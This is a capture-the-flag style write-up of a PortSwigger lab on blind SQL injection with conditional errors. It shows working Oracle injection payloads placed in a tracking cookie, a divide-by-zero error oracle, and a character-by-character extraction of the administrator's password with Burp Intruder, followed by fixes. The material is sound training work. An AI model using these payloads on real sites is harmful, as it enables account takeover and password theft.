# A password read from error pages

`lab` · `sql injection` · `2026-03` · `portswigger web security academy`

![A panel with a lit red 500 lamp and a dark 200 lamp, above twenty boxes with the first letter filled in](password-from-error-pages.px.png)

A shop puts a tracking cookie into a database query and never shows the result. It only breaks or does not break. That is one bit for each request, and it is enough to read the administrator's password.

I did the lab. AI only wrote this page.

## The problem in one picture

```text
 my question                       the page

 "is letter 1 an e?"  ──▶ no  ──▶  200, the shop as normal
 "is letter 1 an f?"  ──▶ YES ──▶  divide by zero ──▶ 500, error
```

I cannot see any data. I can choose when the page breaks. So I make it break only when my guess is right.

## Step 1: Is it SQL?

I added characters to the end of the `TrackingId` cookie:

| Added | Status | What it tells me |
|---|---|---|
| `'` | 500 | an open quote breaks something |
| `''` | 200 | a closed quote does not |

This looks like a text inside a query. To be sure, I put a query of my own between the quotes:

| Added | Status | What it tells me |
|---|---|---|
| `'\|\|(SELECT '')\|\|'` | 500 | valid on many databases, not on this one |
| `'\|\|(SELECT '' FROM dual)\|\|'` | 200 | this is Oracle, which wants a table |
| `'\|\|(SELECT '' FROM not-a-real-table)\|\|'` | 500 | my text really runs as SQL |
| `'\|\|(SELECT '' FROM users WHERE ROWNUM = 1)\|\|'` | 200 | there is a table named `users` |

`ROWNUM = 1` is needed because a query inside a text may return only one row.

## Step 2: Build the question

Oracle has a `CASE`, so an error can depend on a condition. Dividing by zero is the error:

```sql
SELECT CASE WHEN (<question>) THEN TO_CHAR(1/0) ELSE '' END
FROM users WHERE username = 'administrator'
```

I tested it with questions that have known answers. `1=1` gives 500, and `1=2` gives 200. Now a 500 means yes.

## Step 3: How long is it?

| Question | Status | Answer |
|---|---|---|
| `LENGTH(password) > 1` | 500 | yes |
| `LENGTH(password) > 2` | 500 | yes |
| `LENGTH(password) > 3` | 500 | yes |
| `LENGTH(password) > 20` | 200 | no |

The first "no" comes at 20, so the password has 20 characters.

## Step 4: One letter at a time

The question for the first letter is `SUBSTR(password,1,1) = 'a'`. Burp Intruder puts each of the letters a to z and digits 0 to 9 in that place. One answer is different from all the others:

```text
 payload   status   length
 a         200      11531
 b         200      11531
 ...
 f         500       2457   ◀── the first letter is f
 g         200      11531
```

Then `SUBSTR(password,2,1)`, and so on to 20. I wrote down each letter in a text file. Together they are the password, and it opens the administrator's account.

## What I would do better

This way asks "is it a? is it b?", up to 36 questions for each letter. A question with "greater than" cuts the list in half each time:

```text
 one by one   20 letters x up to 36 =  up to 720 requests
 by halves    20 letters x up to  6 =  up to 120 requests
```

It also makes less noise in the logs. I did it the slow way in the lab.

## How to fix it

- Use a prepared statement, so the cookie is always a value and never a part of the query. This removes the flaw completely.
- Treat cookies as user input. They are easy to forget because no form shows them.
- Store passwords as slow, salted hashes. Then a read like this gives a hash and not a password.
- One generic error page is good, but it does not fix this. A 500 beside a 200 is already an answer.

The lab: [Blind SQL injection with conditional errors](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors), a training target made for this.
